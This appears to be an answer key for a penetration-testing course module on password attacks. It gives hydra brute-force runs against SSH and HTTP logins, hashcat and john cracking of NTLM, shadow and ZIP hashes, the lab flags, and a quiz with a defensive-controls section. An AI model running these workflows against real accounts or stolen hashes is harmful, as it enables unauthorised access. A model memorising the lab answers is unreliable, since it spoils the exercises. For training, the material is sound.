# Answers: Password Attacks — worked solutions and quiz

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 12 · Level 200 (OSCP)

Worked solutions for every lab exercise, then a self-check quiz. All commands run inside the attacker
after `docker exec -it pen200-m12-kali bash`, with the tooling installed per the lab setup
(`apt-get install -y hashcat john hydra ncat openssh-client hashid`). From Kali the targets are
`sshtarget.lab:22` and `http://webauth.lab/`; from the host they are `127.0.0.1:2222` and
`127.0.0.1:8088`. Every password and hash below is a **synthetic lab constant** — try each exercise
before reading on.

**Recovered-value summary (for self-checking):**

| Ex. | Artifact | Recovered | Flag / note |
|-----|----------|-----------|-------------|
| 1 | SSH `operator` | `falcon99` | `FLAG{ssh_online_brute_ok}` |
| 2 | HTTP `admin` | `sunshine` | `FLAG{http_basic_brute_ok}` |
| 3 | raw MD5 `d0199f51…` | `basketball` | `-m 0` |
| 3 | NTLM alice/bob/carol | `Welcome1` / `password1` / `Liverpool` | `-m 1000` |
| 4 | shadow `dev` (`$6$`) | `pancake7` | sha512crypt, `-m 1800` |
| 4 | shadow `legacy` (`$1$`) | `trombone` | md5crypt, `-m 500` |
| 4 | shadow `svc` (`$6$`) | — | **uncrackable by design** |
| 5 | mutated NTLM `72f0eefc…` | `Summer2024!` | base `summer` + rule `c $2 $0 $2 $4 $!` |
| 6 | `secret.zip` | `dragonfly` | `FLAG{zip_cracked_offline_ok}` |

---

## Exercise 1 — Online brute force: SSH

Run hydra with the user and password lists against the SSH module, low thread count:

```bash
hydra -L /opt/wordlists/users.txt -P /opt/wordlists/wordlist.txt -t 4 -f ssh://sshtarget.lab
```
```
[22][ssh] host: sshtarget.lab   login: operator   password: falcon99
1 of 1 target successfully completed, 1 valid password found
```

`-t 4` keeps parallelism low (SSH resets aggressive clients and you get false negatives otherwise);
`-f` stops at the first valid pair. Now use the credential and grab the flag:

```bash
ssh operator@sshtarget.lab        # password: falcon99
cat /home/operator/flag.txt
#   FLAG{ssh_online_brute_ok}
```

(Non-interactive check: `sshpass -p falcon99 ssh -o StrictHostKeyChecking=no operator@sshtarget.lab cat flag.txt`.)

**Reasoning / dead ends.** `users.txt` includes several names; only `operator` exists, so hydra reports
one valid pair. If you had used a 14M-word list this would be hopeless online — the point of the small
targeted list. A high `-t` (e.g. 64) commonly produces *missed* valid passwords here because the server
throttles the flood; if hydra finds nothing, lower the threads before blaming the list.

## Exercise 2 — Online brute force: HTTP Basic auth

The page returns 401 until authenticated. Use the `http-get` module with the fixed user `admin`:

```bash
hydra -l admin -P /opt/wordlists/wordlist.txt -f webauth.lab http-get /
```
```
[80][http-get] host: webauth.lab   login: admin   password: sunshine
```

Confirm and read the flag:

```bash
curl -s -u admin:sunshine http://webauth.lab/ | grep FLAG
#   <p>FLAG{http_basic_brute_ok}</p>
```

**Reasoning / dead ends.** `http-get` is correct because the target uses **HTTP Basic auth** (the
`WWW-Authenticate: Basic` 401). If this had been an HTML login *form* you would need
`http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid"` with a failure string — using `http-get`
on a form, or `http-post-form` on Basic auth, is the classic mismatch that makes every guess look
"valid" or "invalid."

## Exercise 3 — Identify and crack: raw MD5 and NTLM

**Identify.** Both files contain 32-hex values, which is ambiguous between raw MD5 and NTLM:

```bash
hashid d0199f51d2728db6011945145a1b607a
#   [+] MD4 / MD5 / NTLM / ... (shape only - many candidates)
```

Resolve by **context**: `rawmd5.txt` is a single bare digest (web-app style) → treat as MD5;
`ntlm.txt` is **pwdump format** (`user:RID:LM:NT:::`) → the 4th field is NTLM.

**Raw MD5 (`-m 0`):**
```bash
hashcat -m 0 /opt/hashes/rawmd5.txt /opt/wordlists/wordlist.txt
hashcat -m 0 /opt/hashes/rawmd5.txt --show
#   d0199f51d2728db6011945145a1b607a:basketball
```

**NTLM (`-m 1000`), pwdump input with `--username`:**
```bash
hashcat -m 1000 --username /opt/hashes/ntlm.txt /opt/wordlists/wordlist.txt
hashcat -m 1000 --username /opt/hashes/ntlm.txt --show
#   alice:1001:...:cf3a5525ee9414229e66279623ed5c58:::  -> Welcome1
#   bob:1002:...:5835048ce94ad0564e29a924a03510ef:::    -> password1
#   carol:1003:...:96d3e89d052ee81604174875eb9de565::: -> Liverpool
```

Same with john:
```bash
john --format=nt --wordlist=/opt/wordlists/wordlist.txt /opt/hashes/ntlm.txt
john --format=nt --show /opt/hashes/ntlm.txt
```

**Reasoning / dead ends.** If you crack `ntlm.txt` with `-m 0` (raw MD5) it exhausts with no result —
silently, because the algorithm is simply different. That silent miss is exactly why identification +
context matters. The LM field (`aad3b435…`) is the "empty LM" placeholder every modern Windows host
shows; you ignore it and crack the NT half.

## Exercise 4 — Crack Linux shadow hashes

john reads the shadow file directly and auto-detects `$6$` and `$1$` per line:

```bash
john --wordlist=/opt/wordlists/wordlist.txt /opt/hashes/shadow.txt
john --show /opt/hashes/shadow.txt
#   dev:pancake7
#   legacy:trombone
#   2 password hashes cracked, 1 left
```

Reproduce one with hashcat — strip the hash field and pick the mode (`$6$` → 1800):

```bash
cut -d: -f2 /opt/hashes/shadow.txt | grep '^\$6\$' > /tmp/sha512.txt
hashcat -m 1800 /tmp/sha512.txt /opt/wordlists/wordlist.txt --show
#   $6$Kx8Zq2Lm$...:pancake7
```
For the md5crypt line use `-m 500`:
```bash
cut -d: -f2 /opt/hashes/shadow.txt | grep '^\$1\$' > /tmp/md5c.txt
hashcat -m 500 /tmp/md5c.txt /opt/wordlists/wordlist.txt --show   # -> trombone
```

**The third account does not crack — and that is correct.** `svc` uses a long random password
(`$6$aB3dEf9h$…`) absent from the wordlist. john reports "1 left"; hashcat exhausts. This is a *strong
password on a slow hash*: the designed-in dead end. Recognising it and moving on is the lesson —
compare how much slower `$6$` ran than the MD5/NTLM cracks in Exercise 3; that slowness is the defence.

## Exercise 5 — Wordlists and rules: crack a mutated password

A plain dictionary run fails, because the plaintext is not literally in the list:

```bash
hashcat -m 1000 /opt/hashes/mutated_ntlm.txt /opt/wordlists/wordlist.txt
#   Status.........: Exhausted        (no crack)
```

The base word `summer` *is* in the list; the password is a mutation of it. Try a shipped rule first:

```bash
hashcat -m 1000 /opt/hashes/mutated_ntlm.txt /opt/wordlists/wordlist.txt \
        -r /usr/share/hashcat/rules/best64.rule
```

`best64` may not contain this exact append, so **write the rule** that produces `summer → Summer2024!`:
capitalise the first letter (`c`), then append `2 0 2 4 !`:

```bash
echo 'c $2 $0 $2 $4 $!' > /tmp/mine.rule
hashcat -m 1000 /opt/hashes/mutated_ntlm.txt /opt/wordlists/wordlist.txt -r /tmp/mine.rule
hashcat -m 1000 /opt/hashes/mutated_ntlm.txt --show
#   72f0eefcc213ea8f350773b831cf2c9c:Summer2024!
```

Rule breakdown: `c` = capitalise first char / lowercase the rest (Summer); `$2 $0 $2 $4` = append the
characters `2`,`0`,`2`,`4`; `$!` = append `!`. Each `$X` appends one literal character. john equivalent:
`john --format=nt --wordlist=/opt/wordlists/wordlist.txt --rules=Jumbo /opt/hashes/mutated_ntlm.txt`
(the broad Jumbo rules catch many such mutations), or a custom `[List.Rules:Mine]` entry in `john.conf`.

**Reasoning / dead ends.** If your run still exhausts, your potfile may hold a stale "not found" — but
hashcat does not cache misses, so re-check the rule syntax (`$` appends, `^` prepends). The takeaway:
rules model *human* password construction (base word + seasonal/number/symbol tweak), which is why
`rockyou.txt` + a rule set cracks far more real hashes than either a bare dictionary or a mask.

## Exercise 6 — Crack a password-protected ZIP

Extract the ZIP's crackable hash, then crack it:

```bash
zip2john /opt/hashes/secret.zip > /tmp/zip.hash
john --wordlist=/opt/wordlists/wordlist.txt /tmp/zip.hash
john --show /tmp/zip.hash
#   secret.zip/vault_notes.txt:dragonfly:...
```

Open the archive and read the flag:

```bash
mkdir -p /tmp/out && cd /tmp/out
unzip -P dragonfly /opt/hashes/secret.zip
cat vault_notes.txt
#   FLAG{zip_cracked_offline_ok}
```

hashcat alternative: `zip2john` output feeds the PKZIP modes (`-m 17200` for the compressed/encrypted
form, `-m 17210` for stored). **Other protected formats, same pattern:** `keepass2john db.kdbx`
(KeePass → hashcat `-m 13400`), `office2john report.docx` (Office), `ssh2john id_rsa` (encrypted SSH
private key → `-m 22921`), `pdf2john file.pdf`, `rar2john a.rar`. The helper extracts a hash; you then
crack that hash exactly like any other.

## Exercise 7 — Capstone: pick the right attack end to end

The classification is driven by *what you hold*:

| Artifact | Online or offline? | Why | Command | Recovered |
|----------|--------------------|-----|---------|-----------|
| NTLM file | **Offline** | You already hold the hashes; no service to talk to. Guess locally against your CPU — fast (NTLM is unsalted and quick). | `hashcat -m 1000 --username /opt/hashes/ntlm.txt /opt/wordlists/wordlist.txt` | `Welcome1`, `password1`, `Liverpool` |
| shadow file | **Offline** | Same — captured hashes. But `$6$` is slow, so use a *small targeted* list, not volume. | `john --wordlist=/opt/wordlists/wordlist.txt /opt/hashes/shadow.txt` | `pancake7`, `trombone` (svc: none) |
| `webauth.lab` login | **Online** | No hash — a reachable live service. You must guess *against it* over the network, so keep the list small and expect lockout/throttling in the real world. | `hydra -l admin -P /opt/wordlists/wordlist.txt -f webauth.lab http-get /` | `sunshine` |

**Defensive note (example).**

| Control | Technique it breaks |
|---------|---------------------|
| Slow salted hashing (bcrypt / Argon2id / high-cost `$6$`) | **Offline cracking** — turns billions of NTLM guesses/sec into a few thousand/sec; a unique salt kills rainbow tables. |
| Account lockout / rate-limiting + fail2ban | **Online brute force** — a handful of failures stops further guesses against the SSH / HTTP login. |
| MFA + banned-password list | **Password spraying** (and guessed/cracked passwords generally) — a correct password alone is not enough, and the common passwords sprays rely on cannot be set. |

The fastest-cracking artifact here is the **NTLM** file (unsalted, fast) — slow salted hashing is the
control that would have made it uncrackable; for the **online login**, lockout/throttling (plus MFA) is
the control that would have stopped the `hydra` run.

---

## Self-check quiz

1. What is the fundamental difference between an online and an offline password attack, and what bounds
   the speed of each?
2. You capture a bare 32-character hexadecimal string. Which two common algorithms could it be, and how
   do you decide which one to crack it as?
3. Why do a **salt** and a **high work factor** matter, and which of the two specifically defeats
   rainbow tables?
4. Name the three attack types on the "guessing ladder" from most to least targeted, and say which one
   yields the most real-world cracks and why.
5. How does **password spraying** differ from classic online brute force, and why does account lockout
   alone fail to stop a well-executed spray?
6. You run `hashcat -m 0` against a file of NTLM hashes and it finishes "Exhausted" with nothing
   cracked. What most likely went wrong, and what tells you so?
7. A colleague cracks a hash, then runs the exact same command again and gets no output. Nothing is
   broken — what happened, and how do you reprint the result?
8. Write a hashcat rule that turns the dictionary word `winter` into `Winter2025!`, and explain each
   transform.
9. You are handed `database.kdbx` (a KeePass vault). Outline the two-step workflow to attack it and name
   the helper tool.
10. For an internet-facing SSH server, give one control that defeats **online** guessing and one that
    makes any **offline** cracking of the resulting shadow hashes economically hopeless.

### Answers

1. **Online** guesses against a live service, so every attempt is a network request the target sees,
   logs, rate-limits and can lock out — speed is bounded by the service (tens/sec at best). **Offline**
   guesses against a captured hash on your own hardware — the target sees nothing, and speed is bounded
   only by your CPU/GPU and the **speed of the hash function** (billions/sec for MD5/NTLM, far fewer for
   bcrypt/`$6$`).
2. **Raw MD5** or **NTLM** — both produce a 32-hex digest. You cannot tell from shape alone (`hashid`
   lists both); you decide from **context**: a Windows SAM/`secretsdump`/pwdump source is NTLM
   (`-m 1000`), a web app's user table is more likely raw MD5 (`-m 0`). Guessing wrong makes the crack
   silently never succeed.
3. A **salt** is a unique per-password random value that makes identical passwords hash differently and
   forces per-hash guessing — it is what **defeats rainbow tables / precomputation**, because no single
   precomputed table works across salts. A **high work factor** (iteration) makes each individual guess
   expensive, slowing *all* guessing (online or offline) by orders of magnitude.
4. **Dictionary (wordlist) → wordlist + rules → mask (brute force)**, most to least targeted.
   **Rules** yield the most real cracks because they model how humans actually build passwords — a base
   dictionary word plus a predictable mutation (capitalise, append year/symbol, leet) — catching
   passwords that are neither in a plain list nor short enough to mask.
5. Classic brute force fixes one **username** and tries many passwords, tripping lockout quickly.
   Spraying fixes one common **password** and tries it across many usernames, paced so each account sees
   only one or two attempts per lockout window. Lockout alone fails because the per-account failure count
   never reaches the threshold; you stop spraying with **MFA**, **banned-password lists**, and detection
   of one password hitting many accounts.
6. The **hash mode is wrong**: NTLM data was run as raw MD5 (`-m 0`) instead of `-m 1000`. The two are
   different algorithms, so no guess ever matches and hashcat reports "Exhausted" with **no error** — the
   silent miss on known-weak input is itself the tell. Fix: identify by context and re-run with
   `-m 1000`.
7. The result is cached in the **potfile** (`hashcat.potfile` / `~/.john/john.pot`); hashcat/john skip
   already-cracked hashes, so a repeat run prints nothing. Reprint with `hashcat ... --show` or
   `john --show`, or delete the pot entry to crack it again.
8. `c $2 $0 $2 $5 $!` — `c` capitalises the first letter and lowercases the rest (`Winter`); `$2 $0 $2
   $5` append the characters `2`,`0`,`2`,`5`; `$!` appends `!`, producing `Winter2025!`. (Each `$X`
   appends one literal character; `^X` would prepend.)
9. (1) Run **`keepass2john database.kdbx > kp.hash`** to extract a crackable hash from the vault; (2)
   crack that hash with john (`john --wordlist=… kp.hash`) or hashcat (`-m 13400`). Same two-step pattern
   as any protected format: `<format>2john` extracts, then you crack the hash.
10. **Online:** account lockout / rate-limiting (or fail2ban, or key-only auth with
    `PasswordAuthentication no`) stops repeated guessing against the service. **Offline:** store the
    passwords with a **slow, salted, iterated hash** (bcrypt / Argon2id / high-cost sha512crypt) so that
    even if `/etc/shadow` is stolen, each guess is thousands of times more expensive — making a
    wordlist/rule attack on a decent password economically hopeless. (Keeping the hashes from being
    stolen at all is the real first line.)
